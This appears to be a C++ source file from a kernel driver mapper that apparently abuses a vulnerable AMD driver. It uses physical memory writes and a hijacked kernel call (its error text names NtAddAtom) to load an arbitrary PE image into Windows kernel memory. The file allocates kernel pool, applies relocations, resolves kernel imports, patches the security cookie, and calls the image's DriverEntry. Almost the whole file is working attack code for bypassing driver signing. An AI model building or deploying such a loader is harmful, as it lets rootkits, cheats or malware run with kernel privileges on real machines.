#include "AmdMap.h"

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <Windows.h>
#include <psapi.h>

#include <cstring>

namespace dl
{
    namespace
    {
        constexpr uint32_t kPoolTypeNonPaged = 0;
        struct RelocBlock
        {
            uint64_t address;
            uint16_t* item;
            uint32_t count;
        };

        struct ImportFunction
        {
            std::string name;
            uint64_t* address;
        };

        struct ImportModule
        {
            std::string moduleName;
            std::vector<ImportFunction> functions;
        };

        void CollectRelocs( void* image, std::vector<RelocBlock>& out )
        {
            const auto nt = ( IMAGE_NT_HEADERS64* ) ( ( uint8_t* ) image +
                ( ( IMAGE_DOS_HEADER* ) image )->e_lfanew );

            const uint32_t dirRva = nt->OptionalHeader
                .DataDirectory[ IMAGE_DIRECTORY_ENTRY_BASERELOC ].VirtualAddress;
            const uint32_t dirSize = nt->OptionalHeader
                .DataDirectory[ IMAGE_DIRECTORY_ENTRY_BASERELOC ].Size;

            if ( !dirRva || !dirSize )
                return;

            auto block = ( IMAGE_BASE_RELOCATION* ) ( ( uint8_t* ) image + dirRva );
            const uint8_t* end = ( uint8_t* ) block + dirSize;

            while ( ( uint8_t* ) block < end && block->SizeOfBlock )
            {
                const uint32_t entryCount = ( block->SizeOfBlock - sizeof( IMAGE_BASE_RELOCATION ) )
                                            / sizeof( uint16_t );
                RelocBlock rb;
                rb.address = ( uint64_t ) image + block->VirtualAddress;
                rb.item = ( uint16_t* ) ( block + 1 );
                rb.count = entryCount;
                out.push_back( rb );
                block = ( IMAGE_BASE_RELOCATION* ) ( ( uint8_t* ) block + block->SizeOfBlock );
            }
        }

        void CollectImports( void* image, std::vector<ImportModule>& out )
        {
            const auto nt = ( IMAGE_NT_HEADERS64* ) ( ( uint8_t* ) image +
                ( ( IMAGE_DOS_HEADER* ) image )->e_lfanew );

            const uint32_t dirRva = nt->OptionalHeader
                .DataDirectory[ IMAGE_DIRECTORY_ENTRY_IMPORT ].VirtualAddress;

            if ( !dirRva )
                return;

            auto desc = ( IMAGE_IMPORT_DESCRIPTOR* ) ( ( uint8_t* ) image + dirRva );

            while ( desc->Name )
            {
                ImportModule mod;
                mod.moduleName = ( const char* ) ( ( uint8_t* ) image + desc->Name );

                const uint64_t thunkRva = desc->OriginalFirstThunk
                    ? desc->OriginalFirstThunk : desc->FirstThunk;
                auto thunk = ( IMAGE_THUNK_DATA64* ) ( ( uint8_t* ) image + thunkRva );
                auto fixup = ( uint64_t* ) ( ( uint8_t* ) image + desc->FirstThunk );

                while ( thunk->u1.AddressOfData )
                {
                    if ( !IMAGE_SNAP_BY_ORDINAL64( thunk->u1.AddressOfData ) )
                    {
                        auto byName = ( IMAGE_IMPORT_BY_NAME* ) ( ( uint8_t* ) image +
                            ( uint32_t ) thunk->u1.AddressOfData );
                        ImportFunction fn;
                        fn.name = ( const char* ) byName->Name;
                        fn.address = fixup;
                        mod.functions.push_back( fn );
                    }

                    ++thunk;
                    ++fixup;
                }

                out.push_back( std::move( mod ) );
                ++desc;
            }
        }

        uint64_t FindKernelModule( const std::string& wantNameLower )
        {
            LPVOID modules[ 1024 ] = { };
            DWORD needed = 0;
            if ( !EnumDeviceDrivers( modules, sizeof( modules ), &needed ) )
                return 0;

            const int count = ( int ) ( needed / sizeof( LPVOID ) );
            for ( int i = 0; i < count; ++i )
            {
                char name[ 128 ] = { };
                if ( GetDeviceDriverBaseNameA( modules[ i ], name, sizeof( name ) ) )
                {
                    std::string lower = name;
                    for ( auto& c : lower )
                        c = ( char ) tolower( ( unsigned char ) c );
                    if ( lower == wantNameLower )
                        return ( uint64_t ) modules[ i ];
                }
            }
            return 0;
        }

        bool FixSecurityCookie( void* image, uint64_t kernelBase )
        {
            const auto nt = ( IMAGE_NT_HEADERS64* ) ( ( uint8_t* ) image +
                ( ( IMAGE_DOS_HEADER* ) image )->e_lfanew );

            const uint32_t dirRva = nt->OptionalHeader
                .DataDirectory[ IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG ].VirtualAddress;
            if ( !dirRva )
                return true;

            auto config = ( IMAGE_LOAD_CONFIG_DIRECTORY* ) ( ( uint8_t* ) image + dirRva );
            if ( !config->SecurityCookie )
                return true;

            uint64_t cookie = config->SecurityCookie - ( uint64_t ) kernelBase
                            + ( uint64_t ) image;
            auto cookiePtr = ( uint64_t* ) cookie;

            if ( *cookiePtr != 0x2B992DDFA232 )
                return true;

            uint64_t fresh = 0x2B992DDFA232 ^ GetCurrentProcessId( ) ^ GetCurrentThreadId( );
            if ( fresh == 0x2B992DDFA232 )
                fresh = 0x2B992DDFA233;

            *cookiePtr = fresh;
            return true;
        }
    }

    AmdMapResult RunAmdMap( AmdMapConfig& cfg )
    {
        AmdMapResult result;

        auto fail = [ &result ]( std::string message )
        {
            result.error = std::move( message );
            return result;
        };

        if ( cfg.subjectImage.empty( ) )
            return fail( "empty subject image" );

        const auto data = cfg.subjectImage.data( );

        const auto dos = ( IMAGE_DOS_HEADER* ) data;
        if ( dos->e_magic != IMAGE_DOS_SIGNATURE )
            return fail( "invalid PE image" );

        const auto nt = ( IMAGE_NT_HEADERS64* ) ( data + dos->e_lfanew );
        if ( nt->Signature != IMAGE_NT_SIGNATURE ||
             nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC )
            return fail( "image is not 64 bit" );

        AmdBackend backend;
        backend.log = cfg.log;
        backend.logCtx = cfg.logCtx;

        std::string openError;
        if ( !backend.Open( cfg.backendSysPath, cfg.donorInfPath, openError ) )
            return fail( openError );

        if ( backend.Version( ) == 0 )
            return fail( "driver version handshake failed" );

        {
            // Scrub inputs: expose before any failure path can lose them.
            const size_t slash = backend.StagedPath( ).find_last_of( "\\/" );
            result.stagedDriverName =
                ( slash == std::string::npos )
                    ? backend.StagedPath( )
                    : backend.StagedPath( ).substr( slash + 1 );
            result.serviceName = backend.ServiceName( );
        }

        {
            if ( cfg.log )
                cfg.log( "stage: pre-alloc probe (no allocation live)", cfg.logCtx );

            uint64_t probeResult = 0;
            const uint64_t probeFn = backend.GetKernelModuleExport(
                backend.NtoskrnlBase( ), "ntoskrnl.exe", "KeGetCurrentIrql" );

            if ( !probeFn )
                return fail( "probe export KeGetCurrentIrql not found" );

            if ( !backend.CallKernelFunction( &probeResult, probeFn, 0, 0, 0 ) )
                return fail( "pre-alloc probe failed - hijack mechanism broken before any allocation" );

            if ( cfg.log )
            {
                char msg[ 160 ];
                sprintf_s( msg, "pre-alloc probe ok: KeGetCurrentIrql=%llu",
                           ( unsigned long long ) probeResult );
                cfg.log( msg, cfg.logCtx );
            }
        }

        const uint32_t imageSize = nt->OptionalHeader.SizeOfImage;
        const uint32_t imagePages = ( imageSize + 0xFFF ) / 0x1000;

        uint64_t poolCtx = 0;
        uint64_t imagePhys = 0;
        uint64_t kernelBase = 0;

        if ( !backend.AllocateContiguous( imagePages, 1, poolCtx, imagePhys, kernelBase ) )
            return fail( "contiguous kernel allocation failed" );

        if ( cfg.log )
        {
            char msg[ 200 ];
            sprintf_s( msg, "contiguous alloc: kernelVa=%llX phys=%llX pages=%u",
                       ( unsigned long long ) kernelBase,
                       ( unsigned long long ) imagePhys,
                       imagePages );
            cfg.log( msg, cfg.logCtx );
        }

        uint64_t realBase = kernelBase;
        bool ok = true;

        do
        {
            if ( cfg.log )
                cfg.log( "stage: local image build", cfg.logCtx );

            uint8_t* local = ( uint8_t* ) VirtualAlloc( nullptr, imageSize,
                                    MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE );
            if ( !local )
            {
                ok = false;
                result.error = "cannot allocate local staging";
                break;
            }

            memcpy( local, data, nt->OptionalHeader.SizeOfHeaders );

            const auto section = IMAGE_FIRST_SECTION( nt );
            for ( int i = 0; i < nt->FileHeader.NumberOfSections; ++i )
            {
                if ( section[ i ].Characteristics & IMAGE_SCN_CNT_UNINITIALIZED_DATA )
                    continue;

                memcpy( local + section[ i ].VirtualAddress,
                        data + section[ i ].PointerToRawData,
                        section[ i ].SizeOfRawData );
            }

            if ( cfg.log )
                cfg.log( "stage: relocations", cfg.logCtx );

            std::vector<RelocBlock> relocs;
            CollectRelocs( local, relocs );

            const int64_t delta = ( int64_t ) ( kernelBase - nt->OptionalHeader.ImageBase );
            for ( const auto& block : relocs )
            {
                for ( uint32_t i = 0; i < block.count; ++i )
                {
                    const uint16_t type = block.item[ i ] >> 12;
                    const uint16_t offset = block.item[ i ] & 0xFFF;

                    if ( type == IMAGE_REL_BASED_DIR64 )
                        * ( uint64_t* ) ( block.address + offset ) += delta;
                }
            }

            if ( !FixSecurityCookie( local, kernelBase ) )
            {
                ok = false;
                result.error = "security cookie fix failed";
                break;
            }

            std::vector<ImportModule> imports;
            CollectImports( local, imports );

            if ( cfg.log )
                cfg.log( "stage: import resolution", cfg.logCtx );

            for ( const auto& mod : imports )
            {
                if ( cfg.log )
                {
                    char msg[ 160 ];
                    sprintf_s( msg, "import module: %s (%u fns)",
                               mod.moduleName.c_str( ),
                               ( unsigned ) mod.functions.size( ) );
                    cfg.log( msg, cfg.logCtx );
                }

                std::string lower = mod.moduleName;
                for ( auto& c : lower )
                    c = ( char ) tolower( ( unsigned char ) c );

                uint64_t moduleBase = FindKernelModule( lower );
                if ( !moduleBase )
                    moduleBase = backend.NtoskrnlBase( );

                for ( const auto& fn : mod.functions )
                {
                    if ( cfg.log )
                    {
                        char msg[ 200 ];
                        sprintf_s( msg, "  resolving %s!%s (iat=%p)",
                                   mod.moduleName.c_str( ),
                                   fn.name.c_str( ),
                                   ( void* ) fn.address );
                        cfg.log( msg, cfg.logCtx );
                    }

                    uint64_t addr = backend.GetKernelModuleExport( moduleBase,
                                                                   mod.moduleName,
                                                                   fn.name );
                    if ( !addr && moduleBase != backend.NtoskrnlBase( ) )
                        addr = backend.GetKernelModuleExport( backend.NtoskrnlBase( ),
                                                              "ntoskrnl.exe",
                                                              fn.name );

                    if ( !addr )
                    {
                        ok = false;
                        result.error = "unresolved import " + fn.name + " (" + mod.moduleName + ")";
                        break;
                    }

                    *fn.address = addr;
                }

                if ( !ok )
                    break;
            }

            if ( !ok )
                break;

            if ( cfg.log )
                cfg.log( "stage: probing mechanism and allocating executable pool", cfg.logCtx );

            uint64_t probeResult = 0;
            const uint64_t probeFn = backend.GetKernelModuleExport(
                backend.NtoskrnlBase( ), "ntoskrnl.exe", "KeGetCurrentIrql" );

            if ( cfg.log && !probeFn )
                cfg.log( "probe export KeGetCurrentIrql not found", cfg.logCtx );

            if ( !probeFn || !backend.CallKernelFunction( &probeResult, probeFn, 0, 0, 0 ) )
            {
                VirtualFree( local, 0, MEM_RELEASE );
                ok = false;
                result.error = "NtAddAtom mechanism failed on harmless probe call";
                break;
            }

            if ( cfg.log )
            {
                char msg[ 160 ];
                sprintf_s( msg, "probe ok: KeGetCurrentIrql=%llu - mechanism works",
                           ( unsigned long long ) probeResult );
                cfg.log( msg, cfg.logCtx );
            }

            if ( cfg.log )
                cfg.log( "stage: writing image to kernel (block writes)", cfg.logCtx );

            {
                bool writeOk = true;
                for ( uint32_t offset = 0; offset < imageSize; offset += 0x100 )
                {
                    const uint16_t chunk = ( uint16_t ) ( ( imageSize - offset ) < 0x100
                                            ? ( imageSize - offset ) : 0x100 );
                    if ( !backend.PhysWrite( imagePhys + offset,
                                             local + offset, chunk ) )
                    {
                        writeOk = false;
                        break;
                    }
                }
                if ( !writeOk )
                {
                    VirtualFree( local, 0, MEM_RELEASE );
                    ok = false;
                    result.error = "image phys write failed";
                    break;
                }
            }

            uint8_t verifyHdr[ 16 ] = { };
            if ( !backend.PhysRead( imagePhys, verifyHdr, 16 ) ||
                 memcmp( verifyHdr, "MZ", 2 ) != 0 )
            {
                VirtualFree( local, 0, MEM_RELEASE );
                ok = false;
                result.error = "image write verification failed";
                break;
            }

            VirtualFree( local, 0, MEM_RELEASE );

            result.mapped = true;
            result.imageBase = realBase;

            const uint64_t entry = kernelBase + nt->OptionalHeader.AddressOfEntryPoint;

            if ( cfg.log )
            {
                char msg[ 200 ];
                sprintf_s( msg, "image staged at kernel %llX entry %llX - calling DriverEntry",
                           ( unsigned long long ) realBase,
                           ( unsigned long long ) entry );
                cfg.log( msg, cfg.logCtx );
            }

            uint64_t status = 0;
            if ( !backend.CallKernelFunction( &status, entry, realBase, 0, 0 ) )
            {
                ok = false;
                result.error = "DriverEntry call failed";
                break;
            }

            if ( status == 0xC000000D )
            {
                ok = false;
                result.error = "entry returned STATUS_INVALID_PARAMETER - patch not executed";
                break;
            }

            result.entered = true;
            result.entryStatus = ( long ) status;
        }
        while ( false );

        if ( cfg.freeAfterEntry && result.entered )
            result.freed = backend.FreeContiguous( poolCtx, imagePages );
        else if ( !result.entered )
            backend.FreeContiguous( poolCtx, imagePages );

        backend.Close( );

        return result;
    }
}
